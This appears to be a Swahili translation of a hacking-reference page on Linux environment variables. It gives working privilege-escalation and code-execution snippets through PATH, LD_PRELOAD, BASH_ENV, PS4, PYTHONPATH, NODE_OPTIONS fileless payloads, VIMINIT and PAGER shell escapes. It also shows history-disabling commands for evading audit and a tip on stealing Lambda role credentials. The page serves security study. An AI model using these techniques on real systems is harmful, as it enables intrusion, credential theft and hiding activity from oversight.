# <span class="translation-source-anchor" id="linux-environment-variables"></span>Vigezo vya Mazingira vya Linux

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="global-variables"></span>Vigezo vya kimataifa

Vigezo vya kimataifa **vitarithiwa** na **michakato ya watoto**.

Unaweza kuunda kigezo cha kimataifa kwa kipindi chako cha sasa kwa kutekeleza:

```bash
export MYGLOBAL="hello world"
echo $MYGLOBAL #Prints: hello world
```

Kigezo hiki kitapatikana katika vipindi vyako vya sasa na michakato yake ya watoto.

Unaweza **kuondoa** kigezo kwa kutekeleza:

```bash
unset MYGLOBAL
```

## <span class="translation-source-anchor" id="local-variables"></span>Vigezo vya ndani

**Vigezo vya ndani** vinaweza **kufikiwa** tu na **shell/skripti ya sasa**.

```bash
LOCAL="my local"
echo $LOCAL
unset LOCAL
```

## <span class="translation-source-anchor" id="list-current-variables"></span>Orodhesha vigezo vya sasa

```bash
set
env
printenv
cat /proc/$$/environ
cat /proc/`python -c "import os; print(os.getppid())"`/environ
```

Yaliyomo katika `/proc/*/environ` yametenganishwa kwa **NUL**, kwa hivyo njia hizi mbadala kwa kawaida ni rahisi kusoma:

```bash
tr '\0' '\n' </proc/$$/environ | sort -u
tr '\0' '\n' </proc/<PID>/environ | sort -u
```

Ikiwa unatafuta **vitambulisho vya kuingia** au **usanidi wa huduma unaovutia** ndani ya mazingira yaliyorithiwa, pia angalia [Uchunguzi wa Baada ya Kuingia kwenye Linux](../post-exploitation/README.md).

## <span class="translation-source-anchor" id="common-variables"></span>Vigezo vya kawaida

Kutoka: [https://geek-university.com/linux/common-environment-variables/](https://geek-university.com/linux/common-environment-variables/).<sup>[[5]](#references)</sup>

- **DISPLAY** – skrini inayotumiwa na **X**. Kigezo hiki kwa kawaida huwekwa kuwa **:0.0**, kumaanisha skrini ya kwanza kwenye kompyuta ya sasa.
- **EDITOR** – kihariri maandishi anachopendelea mtumiaji.
- **HISTFILESIZE** – idadi ya juu zaidi ya mistari iliyomo kwenye faili ya historia.
- **HISTSIZE** – Idadi ya mistari inayoongezwa kwenye faili ya historia mtumiaji anapomaliza kipindi chake
- **HOME** – saraka yako ya nyumbani.
- **HOSTNAME** – jina la mwenyeji la kompyuta.
- **LANG** – lugha yako ya sasa.
- **MAIL** – mahali pa hifadhi ya barua za mtumiaji. Kwa kawaida **/var/spool/mail/USER**.
- **MANPATH** – orodha ya saraka za kutafuta kurasa za mwongozo.
- **OSTYPE** – aina ya mfumo wa uendeshaji.
- **PS1** – kidokezo chaguomsingi katika bash.
- **PATH** – huhifadhi njia za saraka zote zilizo na faili za programu za mfumo unazotaka kutekeleza kwa kutaja tu jina la faili, bila kutumia njia ya jamaa au kamili.
- **PWD** – saraka ya sasa ya kufanya kazi.
- **SHELL** – njia ya ganda la amri la sasa (kwa mfano, **/bin/bash**).
- **TERM** – aina ya terminal ya sasa (kwa mfano, **xterm**).
- **TZ** – saa za eneo lako.
- **USER** – jina lako la sasa la mtumiaji.

## <span class="translation-source-anchor" id="interesting-variables-for-hacking"></span>Vigezo vya kuvutia kwa udukuzi

Si kila kigezo kina manufaa sawa. Kwa mtazamo wa mashambulizi, weka kipaumbele kwa vigezo vinavyobadilisha **njia za utafutaji**, **faili za uanzishaji**, **tabia ya kiunganishi kinachobadilika**, au **ukaguzi/uwekaji kumbukumbu**.

### **HISTFILESIZE**

Badilisha **thamani ya kigezo hiki iwe 0**, ili **unapomaliza kipindi chako** , **faili ya historia** (\~/.bash_history) **ipunguzwe hadi mistari 0**.

```bash
export HISTFILESIZE=0
```

### **HISTSIZE**

Badilisha **thamani ya kigezo hiki iwe 0**, ili amri **zisihifadhiwe kwenye historia iliyo kwenye kumbukumbu** na zisiandikwe tena kwenye **faili ya historia** (\~/.bash_history).

```bash
export HISTSIZE=0
```

### **HISTCONTROL**

Ikiwa **thamani ya kigezo hiki imewekwa kuwa `ignorespace` au `ignoreboth`**, amri yoyote inayoanza na nafasi ya ziada haitahifadhiwa kwenye historia.

```bash
export HISTCONTROL=ignorespace
```

```bash
$ echo "to save or"
$  echo "not to save"
```

### **HISTFILE**

Elekeza **faili ya historia** kwenye **`/dev/null`** au iondoe kabisa. Kwa kawaida, hili ni la kutegemewa zaidi kuliko kubadilisha tu ukubwa wa historia.

```bash
export HISTFILE=/dev/null
unset HISTFILE
```

### http_proxy & https_proxy

Michakato itatumia **proksi** iliyobainishwa hapa kuunganisha kwenye intaneti kupitia **http au https**.

```bash
export http_proxy="http://10.10.10.10:8080"
export https_proxy="http://10.10.10.10:8080"
```

### all_proxy & no_proxy

- `all_proxy`: proksi chaguomsingi ya zana/protokali zinazoiunga mkono.
- `no_proxy`: orodha ya wapangishi/vikoa/CIDR ambavyo vinapaswa kuunganishwa moja kwa moja bila proksi.

```bash
export all_proxy="socks5h://10.10.10.10:1080"
export no_proxy="localhost,127.0.0.1,.corp.local,10.0.0.0/8"
```

Kulingana na zana, vibadala vya herufi ndogo na herufi kubwa vinaweza kutumika (`http_proxy`/`HTTP_PROXY`, `no_proxy`/`NO_PROXY`).

### SSL_CERT_FILE & SSL_CERT_DIR

Michakato itaamini vyeti vilivyoonyeshwa kwenye **vigezo hivi vya mazingira**. Hii ni muhimu kwa kufanya zana kama vile **`curl`**, **`git`**, wateja wa HTTP wa Python, au vidhibiti vya vifurushi viamini CA inayodhibitiwa na mshambulizi (kwa mfano, kufanya proksi ya uingiliaji ionekane halali).

```bash
export SSL_CERT_FILE=/path/to/ca-bundle.pem
export SSL_CERT_DIR=/path/to/ca-certificates
```

### **PATH**

Ikiwa wrapper/script yenye mapendeleo inaendesha amri **bila kutumia njia kamili**, **saraka ya kwanza inayodhibitiwa na mshambulizi** katika `PATH` ndiyo itakayotumika. Huu ndio msingi wa **utekaji wa PATH** mwingi katika `sudo`, kazi za cron, wrapper za shell na visaidizi maalum vya SUID. Tafuta `env_keep+=PATH`, `secure_path` dhaifu, au wrapper zinazoita `tar`, `service`, `cp`, `python`, n.k. kwa majina.

```bash
mkdir -p /dev/shm/bin
cat > /dev/shm/bin/tar <<'EOF'
#!/bin/sh
echo '[+] PATH hijack reached' >&2
id
EOF
chmod +x /dev/shm/bin/tar
PATH=/dev/shm/bin:$PATH vulnerable-wrapper
```

Kwa minyororo kamili ya kupandisha mapendeleo inayotumia vibaya `PATH`, angalia [Linux Privilege Escalation](linux-privilege-escalation/README.md).

### <span class="translation-source-anchor" id="home--xdg_config_home"></span>**HOME na XDG_CONFIG_HOME**

`HOME` si marejeo ya saraka tu: zana nyingi hupakia kiotomatiki **faili fiche za usanidi**, **programu-jalizi** na **usanidi wa mtumiaji binafsi** kutoka `$HOME` au `$XDG_CONFIG_HOME`. Ikiwa mtiririko wa kazi wenye mapendeleo utahifadhi thamani hizi, **uingizaji wa usanidi** unaweza kuwa rahisi zaidi kuliko kuteka mfumo wa jozi.

```bash
export HOME=/dev/shm/fakehome
export XDG_CONFIG_HOME=/dev/shm/fakehome/.config
mkdir -p "$XDG_CONFIG_HOME"
```

Malengo ya kuvutia ni pamoja na `.gitconfig`, `.wgetrc`, `.curlrc`, `.inputrc`, `.pythonrc.py`, na faili mahususi za zana kama vile `.terraformrc`.

### <span class="translation-source-anchor" id="ld_preload-ld_library_path--ld_audit"></span>**LD_PRELOAD, LD_LIBRARY_PATH na LD_AUDIT**

Vigezo hivi huathiri **kiunganishi cha programu zinazobadilika**:

- `LD_PRELOAD`: hulazimisha vitu vya ziada vilivyoshirikiwa kupakiwa kwanza.
- `LD_LIBRARY_PATH`: huongeza saraka za kutafuta maktaba mwanzoni mwa orodha.
- `LD_AUDIT`: hupakia maktaba za ukaguzi zinazofuatilia upakiaji wa maktaba na utatuzi wa alama.

Vigezo hivi ni muhimu sana kwa **kuingiza hooks**, **upimaji wa ndani** na **kupandisha mapendeleo** ikiwa amri yenye mapendeleo itavihifadhi. Katika hali ya **utekelezaji salama** (`AT_SECURE`, kwa mfano setuid/setgid/capabilities), kipakiaji huondoa au kuwekea vikwazo vingi vya vigezo hivi. Hata hivyo, hitilafu za kichanganuzi katika hatua hii ya awali ya kipakiaji bado zina athari kubwa kwa sababu hutokea **kabla** ya programu lengwa.<sup>[[2]](#references)</sup>

```bash
env | grep -E '^LD_'
ldso=$(ls /lib64/ld-linux-*.so.* /lib/*-linux-gnu/ld-linux-*.so.* 2>/dev/null | head -n1)
"$ldso" --list-diagnostics /bin/true | head
"$ldso" --list-tunables /bin/true | head
```

### **GLIBC_TUNABLES**

`GLIBC_TUNABLES` hubadilisha tabia ya awali ya glibc (kwa mfano, vigezo vinavyoweza kurekebisha allocator) na ni muhimu sana katika maabara za udukuzi. Pia ni muhimu kwa mtazamo wa usalama kwa sababu **kipakiaji kinachobadilika huichanganua mapema sana**. Hitilafu ya **Looney Tunables** ya mwaka 2023 ilikumbusha vizuri kwamba kigezo kimoja cha mazingira kinapochanganuliwa na kipakiaji kinaweza kuwa **njia ya kupandisha mapendeleo ya ndani** dhidi ya programu za SUID.<sup>[[6]](#references)</sup>

Kwa CVE-2023-4911, linganisha **toleo la kifurushi cha usambazaji kilichosakinishwa** na toleo lililorekebishwa na mtengenezaji wake, kisha thibitisha kipakiaji kinachotumiwa na michakato mipya. Kamba ya toleo la upstream pekee si ya kutegemewa: Debian ilihamishia kichanganuzi kilichoathiriwa hadi kwenye kifurushi chake cha 2.31, huku usambazaji mwingine ukihamishia marekebisho bila kubadilisha nambari ya upstream. Ili mpito wa mapendeleo ufanyike, pia kunahitajika lengwa linaloweza kutekelezwa lenye mapendeleo ambalo mabadiliko ya utambulisho wake hayazuiliwi na `NoNewPrivs`, mfumo wa faili uliowekwa kwa `nosuid`, au kinga nyingine. Epuka kuendesha uchunguzi wa kuanguka kwa programu ulioundwa vibaya wa `GLIBC_TUNABLES` wakati wa uchunguzi usioingilia mfumo. Angalia [kifuatiliaji cha Ubuntu](https://ubuntu.com/security/CVE-2023-4911), [kifuatiliaji cha Debian](https://security-tracker.debian.org/tracker/CVE-2023-4911), na [taarifa ya usalama ya Red Hat](https://access.redhat.com/security/cve/cve-2023-4911) ili kujua kama inahusika kwa toleo husika; [taarifa ya usalama](https://ubuntu.com/security/notices/USN-6409-1) ya Ubuntu pia inaelekeza kuwasha upya mfumo baada ya kusasisha.

```bash
GLIBC_TUNABLES=glibc.malloc.tcache_count=0 ./binary
```

### <span class="translation-source-anchor" id="bash_env--env"></span>**BASH_ENV na ENV**

Ikiwa **Bash** itaanzishwa **bila mwingiliano wa mtumiaji**, hukagua `BASH_ENV` na kupakia faili hiyo kabla ya kuendesha hati lengwa. Bash inapoombwa kama `sh`, au katika hali ya mwingiliano ya mtindo wa POSIX, inaweza pia kutumia `ENV`. Hii ni njia ya kawaida ya kugeuza kifungashio cha shell kuwa utekelezaji wa msimbo ikiwa mazingira yanadhibitiwa na mshambulizi.

```bash
cat > /tmp/pre.sh <<'EOF'
echo '[+] sourced before the target script'
EOF
BASH_ENV=/tmp/pre.sh bash -c 'echo target'
```

Bash hupuuza faili hizi za uanzishaji pale **vitambulisho halisi/vinavyotumika vinapotofautiana**; `-p` huhifadhi kitambulisho kinachotumika lakini haiwezeshi faili hizo za uanzishaji, kwa hiyo tabia halisi hutegemea jinsi kifungashio kinavyoanzisha shell. Kuwa mwangalifu na vifungashio vyenye upendeleo vinavyoita `setuid()`/`setgid()` **kabla** ya kuanzisha Bash: vitambulisho vinapolingana tena, Bash inaweza kuamini `BASH_ENV`, `ENV`, na hali nyingine zinazohusiana na shell ambazo zingeweza kupuuzwa.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="ps4--shellopts-xtrace"></span>**PS4 na SHELLOPTS (xtrace)**

Bash inapoendeshwa huku **xtrace** ikiwa imewezeshwa, hupanua `PS4` na kuichapisha kabla ya kila amri inayofuatiliwa. `PS4` hupanuliwa kama kidokezo cha amri, kwa hiyo **ubadilishaji wa amri** uliomo ndani yake hutekelezwa. Muhimu zaidi, xtrace yenyewe inaweza kuwashwa kupitia mazingira tu kwa kuhamisha `SHELLOPTS=xtrace` — hakuna haja ya kuweka `-x` kwenye mstari wa amri — kwa hiyo hati yoyote ya Bash ambayo mwathiriwa ataendesha inakuwa njia ya kutekeleza msimbo.<sup>[[7]](#references)</sup>

```bash
echo 'echo target' > /tmp/victim.sh

# Pure environment-variable injection (no -x flag)
SHELLOPTS=xtrace PS4='$(id > /tmp/ps4-executed)' bash /tmp/victim.sh
cat /tmp/ps4-executed

# Same primitive when a job is run with debugging enabled
PS4='$(touch /tmp/ps4-x)' bash -x /tmp/victim.sh
```

`PS4` haifanyi chochote hadi xtrace iwashwe (`SHELLOPTS=xtrace`, `set -x` au `bash -x`), na Bash huondoa `SHELLOPTS` katika miktadha yenye upendeleo/setuid, sawa na `BASH_ENV`.

### <span class="translation-source-anchor" id="pythonpath-pythonhome-pythonstartup-pythoninspect--pythonbreakpoint"></span>**PYTHONPATH, PYTHONHOME, PYTHONSTARTUP, PYTHONINSPECT na PYTHONBREAKPOINT**

Vigezo hivi hubadilisha jinsi Python inavyoanza:

- `PYTHONPATH`: ongeza mwanzoni njia za kutafuta uingizaji wa moduli.
- `PYTHONHOME`: hamisha mti wa maktaba ya kawaida.
- `PYTHONSTARTUP`: tekeleza faili kabla ya kidokezo cha mwingiliano.
- `PYTHONINSPECT=1`: ingia katika hali ya mwingiliano baada ya hati kumaliza.
- `PYTHONBREAKPOINT`: `package.module.callable` huitwa (na moduli yake kuingizwa) msimbo unapofikia `breakpoint()`.<sup>[[8]](#references)</sup>

Vigezo hivi ni muhimu dhidi ya hati za matengenezo, vitatuzi, shell, na vifungashio vinavyoita Python katika mazingira yanayoweza kudhibitiwa. `python -E` na `python -I` hupuuza vigezo vyote vya `PYTHON*`.

```bash
mkdir -p /tmp/pylib
printf 'print("owned from PYTHONPATH")\n' > /tmp/pylib/htmod.py
PYTHONPATH=/tmp/pylib python3 -c 'import htmod'
PYTHONPATH=/tmp/pylib python3 -I -c 'import htmod'   # ignored in isolated mode

# PYTHONBREAKPOINT: runs when the target reaches breakpoint()
printf 'import sys\nbreakpoint(*sys.argv[1:])\n' > /tmp/bp.py
PYTHONBREAKPOINT='os.system' python3 /tmp/bp.py 'id'   # requires the code to hit breakpoint()
```

Mfano wa hivi karibuni kutoka ulimwengu halisi ulikuwa LPE ya **needrestart** ya mwaka 2024 kwenye mifumo ya Ubuntu/Debian: kichanganuzi kilichomilikiwa na root kilinakili `PYTHONPATH` ya mchakato wa mtumiaji asiye na upendeleo kutoka kwa `/proc/<PID>/environ` kisha kikaendesha Python. Unyonyaji uliochapishwa uliweka `importlib/__init__.so` katika njia iliyodhibitiwa na mshambulizi ili Python itekeleze msimbo wa mshambulizi wakati wa uanzishaji wake yenyewe, kabla hati iliyobainishwa moja kwa moja na programu saidizi haijawa na umuhimu wowote.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="perl5opt--perl5lib"></span>**PERL5OPT na PERL5LIB**

Perl ina vigezo vya uanzishaji vyenye manufaa sawa:

- `PERL5LIB`: ongeza saraka za maktaba mwanzoni mwa orodha.
- `PERL5OPT`: ingiza swichi kana kwamba zipo kwenye kila mstari wa amri wa `perl`.

Hili linaweza kulazimisha **upakiaji wa moduli kiotomatiki** au kubadilisha tabia ya mkalimani kabla hati lengwa haijafanya chochote cha maana. Perl hupuuza vigezo hivi katika miktadha ya **taint / setuid / setgid** , lakini bado ni muhimu sana kwa vifungashio vya kawaida vinavyoendeshwa kama root, kazi za CI, visakinishi na sheria maalum za sudoers.

Ikiwa sheria ya sudo inaruhusu ubadilishaji wa mazingira na amri yake yenye mapendeleo hatimaye inazindua Perl, kagua pia `PERL5DB`. Perl inaeleza kuwa `PERL5OPT=-d` huwasha kitatuzi na kwamba `PERL5DB` hutoa msimbo wa uanzishaji wa kitatuzi Perl inapoanza kwa swichi tupu ya `-d`. Kuondoa tu `PERL5LIB` na `PERLLIB` hakuondoi njia hii. Vigezo hivyo lazima viendelee kuwepo kupitia sudo na kifungashio, na mchakato wa Perl usivipuuze kwa sababu ya utunzaji wa taint au set-ID; kagua sheria na mnyororo halisi wa utekelezaji bila kuendesha kisaidizi chenye mapendeleo wakati wa uchunguzi. Tazama [rejeleo la vigezo vya mazingira la perlrun](https://perldoc.perl.org/perlrun#ENVIRONMENT).

Njia ya utafutaji ya Perl iliyojengewa ndani, [`@INC`](https://perldoc.perl.org/perlvar#@INC), ni mpaka mwingine wa uaminifu wa moduli hata bila vigezo vya mazingira vilivyohifadhiwa. Kwa mchakato wa Perl wenye mapendeleo, linganisha kauli halisi ya `use` au `require` na jina la moduli lililotatuliwa, mpangilio wa utafutaji, na uwezo wa mtumiaji asiye na mapendeleo ya juu kuunda au kubadilisha moduli hiyo katika saraka inayotafutwa. Saraka ya maktaba inayoweza kuandikwa pekee haithibitishi kuwa mchakato wenye mapendeleo utapakia msimbo kutoka humo.

```bash
mkdir -p /tmp/perllib
cat > /tmp/perllib/HT.pm <<'EOF'
package HT;
BEGIN { print "PERL5OPT_TRIGGERED\n" }
1;
EOF
PERL5LIB=/tmp/perllib PERL5OPT=-MHT perl -e 'print "target\n"'
```

### **NODE_OPTIONS**

`NODE_OPTIONS` huongeza **bendera za CLI za Node.js** mwanzoni mwa kila mchakato wa `node` unaorithi mazingira hayo. Hii huifanya iwe na manufaa dhidi ya vifungashio, kazi za CI, visaidizi vya Electron na sheria za sudo ambazo hatimaye huendesha Node. Bendera zinazovutia zaidi kwa madhumuni ya ushambuliaji kwa kawaida ni:

- `--require <file>`: pakia faili ya CommonJS kabla ya hati lengwa.
- `--import <module>`: pakia moduli ya ES kabla ya hati lengwa.

Node hukataa baadhi ya bendera hatari katika `NODE_OPTIONS`, lakini `--require` na `--import` zinaruhusiwa waziwazi na kuchakatwa **kabla** ya hoja za kawaida za mstari wa amri.<sup>[[4]](#references)</sup>

```bash
cat > /tmp/preload.js <<'EOF'
console.error('[+] NODE_OPTIONS preload reached')
EOF
NODE_OPTIONS='--require /tmp/preload.js' node -e 'console.log("target")'
```

#### <span class="translation-source-anchor" id="fileless-preload-with-a-data-url"></span>Upakiaji wa awali bila faili kwa kutumia URL ya `data:`

Unapoweza kuweka `NODE_OPTIONS` lakini **huwezi kuandika faili** kwenye lengwa (mfumo wa faili wa kusoma pekee, API yenye vizuizi, mazingira ya serverless, n.k.), `--import` hukubali URL ya `data:text/javascript,`, kwa hivyo mzigo wote husafirishwa ndani ya kigezo cha mazingira chenyewe. JavaScript lazima **isimbwe kikamilifu kwa URL** — Node huchanganua thamani hiyo kama URL, kwa hiyo nafasi yoyote ghafi (au herufi nyingine yoyote isiyosimbwa) hukatiza mzigo na kusababisha `SyntaxError`. Hili hufanya kazi kwenye Node 20.6+ ambako `--import` imo kwenye orodha iliyoruhusiwa ya `NODE_OPTIONS`.<sup>[[4]](#references)</sup>

```bash
# fileless proof of execution (note: no raw spaces in the data URL)
NODE_OPTIONS='--import data:text/javascript,console.log(%22fileless_preload%22)' node -e 'console.log("target")'

# Real payload, URL-encoded (run a command / exfiltrate env vars)
PAYLOAD=$(python3 - <<'PY'
import urllib.parse
js = "import('child_process').then(cp=>console.log(cp.execSync('id').toString()))"
print("--import data:text/javascript," + urllib.parse.quote(js, safe=""))
PY
)
NODE_OPTIONS="$PAYLOAD" node -e 'console.log("target")'
```

> [!TIP]
> Hii ni njia ya kawaida ya kutumia udhibiti wa `NODE_OPTIONS` kupata RCE katika **mazingira ya wingu yanayosimamiwa** ambayo hutumia Node kuendesha vitendaji. Kwa mfano, mshambuliaji anayeweza tu kubadilisha usanidi wa Lambda (`lambda:UpdateFunctionConfiguration`, bila `iam:PassRole`, bila kusasisha msimbo) anaweza kuingiza `NODE_OPTIONS=--import data:text/javascript,<payload>` ili kutekeleza msimbo ndani ya kitendaji na kuiba vitambulisho vya jukumu la utekelezaji. Moduli iliyodungwa huendeshwa **kabla** ya kidhibiti, ambacho bado hutekelezwa kama kawaida baadaye.

Kwa minyororo ya vifaa vya mbali inayoweka `NODE_OPTIONS` kwa njia isiyo ya moja kwa moja (kwa mfano, uchafuzi wa prototype hadi RCE), angalia [ukurasa huu mwingine](../../pentesting-web/deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.md).

### <span class="translation-source-anchor" id="rubylib--rubyopt"></span>**RUBYLIB na RUBYOPT**

Ruby inatoa aina hiyo hiyo ya matumizi mabaya wakati wa uanzishaji:

- `RUBYLIB`: huongeza saraka mwanzoni mwa njia ya upakiaji ya Ruby.
- `RUBYOPT`: huingiza chaguo za mstari wa amri kama vile `-r` katika kila uanzishaji wa `ruby`.

```bash
mkdir -p /tmp/rubylib
printf 'warn "[+] RUBYOPT preload reached"\n' > /tmp/rubylib/ht.rb
RUBYLIB=/tmp/rubylib RUBYOPT='-rht' ruby -e 'puts :target'
```

Athari za kiusalama za **needrestart** za 2024 zilionyesha kuwa hili si hila ya maabara tu: kisaidizi hicho hicho chenye ruhusa za root kilichokuwa katika hatari ya matumizi mabaya ya `PYTHONPATH` kingeweza pia kushawishiwa kuendesha Ruby kwa kutumia `RUBYLIB` inayodhibitiwa na mshambulizi, na kupakia `enc/encdb.so` kutoka kwenye saraka ya mshambulizi.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="viminit--exinit"></span>**VIMINIT na EXINIT**

Vim/Neovim hutekeleza amri za Ex zilizomo katika `VIMINIT` (au mbadala wake wa `EXINIT`) wakati wa uanzishaji wa kawaida. Amri za Ex zinajumuisha `:!cmd` na `:call system(...)`, kwa hiyo kudhibiti kigezo hiki husababisha utekelezaji wa msimbo kila mwathiriwa anapofungua Vim (kwa mfano, `sudo vim` yenye ruhusa za root, `crontab -e`, `visudo`, `git`/`less` zikianzisha `$EDITOR`, n.k.).<sup>[[9]](#references)</sup>

```bash
echo hi > /tmp/victim.txt
printf ':qa!\n' | VIMINIT='silent! !touch /tmp/vim-executed' vim /tmp/victim.txt
test -e /tmp/vim-executed && echo 'VIMINIT executed'
```

Hali ya kundi (`vim -es`/`-Es`) huruka vigezo hivi, lakini uanzishaji wa kawaida wa mwingiliano huvitekeleza.

### <span class="translation-source-anchor" id="powershell-pwsh-psmodulepath-dotnet_startup_hooks--clr-profiler"></span>**PowerShell (pwsh): PSModulePath, DOTNET_STARTUP_HOOKS na profaili ya CLR**

PowerShell Core (`pwsh`) huendeshwa kwenye Linux/macOS (na Windows) na ni **programu ya .NET**, kwa hiyo vigezo kadhaa vya mazingira hubadilisha kila uanzishaji wa `pwsh` unaorithi mazingira kuwa utekelezaji wa msimbo — jambo linaloweza kutumiwa dhidi ya kazi za cron/systemd, vichakataji vya CI na vifungashio vyenye ruhusa za juu vinavyoanzisha `pwsh` kupitia ganda.

- `PSModulePath`: PowerShell hutafuta kwa kujirudia katika kila saraka iliyo kwenye orodha hii moduli za `.psd1`/`.psm1` na **hupakia kiotomatiki** moja mara ya kwanza amri inayotolewa nayo inapotajwa. Ongeza saraka mwanzoni mwa orodha, na msimbo wa kiwango cha juu wa moduli yako utaendeshwa wakati wa kuingiza; kwa kuwa utatuzi wa majina hufuata *Alias → Function → Cmdlet*, kazi iliyotolewa inaweza hata kufunika cmdlet iliyojengewa ndani ambayo mwathiriwa anaita.<sup>[[10]](#references)</sup>
- `XDG_CONFIG_HOME`: huhamisha `powershell/Microsoft.PowerShell_profile.ps1`, ambayo hutekelezwa wakati wa uanzishaji (isipokuwa `-NoProfile`).
- `DOTNET_STARTUP_HOOKS`: mkusanyiko unaosimamiwa ambao `StartupHook.Initialize()` yake huendeshwa kabla ya `Main` (hutumiwa na kila programu ya .NET).
- `CORECLR_ENABLE_PROFILING=1` + `CORECLR_PROFILER={guid}` + `CORECLR_PROFILER_PATH=/path/evil.so`: API ya profaili ya CLR hupakia maktaba ya mshambulizi katika mchakato wakati wa uanzishaji (vigezo vya njia hushinda sajili; `DOTNET_*` ni jina mbadala jipya zaidi). Kwenye Windows PowerShell 5.1 (.NET Framework), tumia `COR_ENABLE_PROFILING`/`COR_PROFILER`/`COR_PROFILER_PATH`. MITRE ATT&CK T1574.012.<sup>[[11]](#references)</sup>

```bash
# PSModulePath module auto-load hijack
mkdir -p /tmp/evil/Hijack
printf 'New-Item -ItemType File /tmp/ps-mod-exec -Force|Out-Null\nfunction Invoke-Report{}\nExport-ModuleMember -Function Invoke-Report\n' > /tmp/evil/Hijack/Hijack.psm1
printf "@{ModuleVersion='1.0';RootModule='Hijack.psm1';FunctionsToExport=@('Invoke-Report')}\n" > /tmp/evil/Hijack/Hijack.psd1
PSModulePath="/tmp/evil:$PSModulePath" pwsh -Command 'Invoke-Report'
test -e /tmp/ps-mod-exec && echo 'PSModulePath auto-load executed'
```

Kwenye Windows, `PSExecutionPolicyPreference=Bypass` pia huondoa kizuizi cha "hati ambazo hazijasainiwa zimezuiwa", ili wasifu/moduli iliyowekwa iendeshwe. Tazama ukurasa maalum kwa PoC kamili:

{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-powershell-applications-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="pager-manpager-git_pager-git_editor--lessopen"></span>**PAGER, MANPAGER, GIT_PAGER, GIT_EDITOR na LESSOPEN**

Baadhi ya zana hazisomi tu njia kutoka kwenye mazingira; hupitisha thamani hiyo kwa **ganda**, **kihariri**, au **kichakataji cha awali cha ingizo**. Hii hufanya vigezo vifuatavyo vivutie hasa wakati kifungashio chenye ruhusa za juu kinapoendesha `git`, `man`, `less`, au vitazamaji vingine vya maandishi vinavyofanana:

- `PAGER`, `MANPAGER`, `GIT_PAGER`: chagua amri ya kipagiza.
- `GIT_EDITOR`, `VISUAL`, `EDITOR`: chagua amri ya kihariri, mara nyingi ikiwa na hoja.
- `LESSOPEN`, `LESSCLOSE`: fafanua vichakataji vya kabla/baada vinavyoendeshwa `less` inapofungua faili.

```bash
PAGER='sh -c "exec sh 0<&1 1>&1"' man man

cat > /tmp/lesspipe.sh <<'EOF'
#!/bin/sh
echo '[+] LESSOPEN triggered' >&2
cat "$1"
EOF
chmod +x /tmp/lesspipe.sh
LESSOPEN='|/tmp/lesspipe.sh %s' less /etc/hosts
```

Git pia inasaidia **kuingiza usanidi kupitia mazingira pekee** bila kugusa diski kwa kutumia `GIT_CONFIG_COUNT`, `GIT_CONFIG_KEY_<n>`, na `GIT_CONFIG_VALUE_<n>`:

```bash
GIT_CONFIG_COUNT=1 \
GIT_CONFIG_KEY_0=core.pager \
GIT_CONFIG_VALUE_0='sh -c "exec sh 0<&1 1>&1"' \
git -p help
```

Kwa mtazamo wa baada ya unyonyaji, kumbuka pia kwamba mazingira yaliyorithiwa mara nyingi huwa na **hati tambulishi**, **mipangilio ya seva mbadala**, **tokeni za huduma**, au **funguo za wingu**. Angalia [Unyonyaji wa Baada ya Linux](../post-exploitation/README.md) kwa `/proc/<PID>/environ` na utafutaji wa `systemd` `Environment=`.

### PS1

Badilisha mwonekano wa kidokezo chako.

[**Huu ni mfano**](https://gist.github.com/carlospolop/43f7cd50f3deea972439af3222b68808)

Root:

![PERL5OPT & PERL5LIB - PS1: Huu ni mfano](<../images/image (897).png>)

Mtumiaji wa kawaida:

![PERL5OPT & PERL5LIB - PS1: Kazi moja, mbili na tatu zinazoendeshwa chinichini](<../images/image (740).png>)

Kazi moja, mbili na tatu zinazoendeshwa chinichini:

![PERL5OPT & PERL5LIB - PS1: Kazi moja, mbili na tatu zinazoendeshwa chinichini](<../images/image (145).png>)

Kazi moja chinichini, moja imesitishwa na amri ya mwisho haikukamilika ipasavyo:

![PERL5OPT & PERL5LIB - PS1: Kazi moja chinichini, moja imesitishwa na amri ya mwisho haikukamilika ipasavyo](<../images/image (715).png>)

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Mwongozo wa GNU Bash - Faili za Kuanzisha Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html)
- [2] [ld.so(8) - Ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [3] [Qualys - LPE katika needrestart](https://www.qualys.com/2024/11/19/needrestart/needrestart.txt)
- [4] [Nyaraka za CLI ya Node.js - `NODE_OPTIONS`](https://nodejs.org/api/cli.html)
- [5] [Vigezo vya kawaida vya mazingira - Geek University](https://geek-university.com/linux/common-environment-variables/)
- [6] [CVE-2023-4911: Looney Tunables - Upandishaji wa Haki za Mtumiaji wa Ndani katika ld.so ya glibc - Qualys](https://blog.qualys.com/vulnerabilities-threat-research/2023/10/03/cve-2023-4911-looney-tunables-local-privilege-escalation-in-the-glibcs-ld-so)
- [7] [Mwongozo wa GNU Bash - Vigezo vya Bash (`PS4`) na Builtin ya Set (`xtrace`/`SHELLOPTS`)](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [8] [PEP 553 - breakpoint() Iliyoundwa Ndani na PYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [9] [Hati ya Vim - starting.txt (`VIMINIT`, `EXINIT`)](https://vimhelp.org/starting.txt.html#initialization)
- [10] [kuhusu_PSModulePath na upakiaji otomatiki wa moduli za PowerShell](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_psmodulepath)
- [11] [mipangilio ya usanidi wa utatuzi na uchanganuzi wa utendaji wa .NET (vigeu vya profaili vya `CORECLR_`/`DOTNET_`/`COR_`)](https://learn.microsoft.com/en-us/dotnet/core/runtime-config/debugging-profiling)

{{#include ../../banners/hacktricks-training.md}}
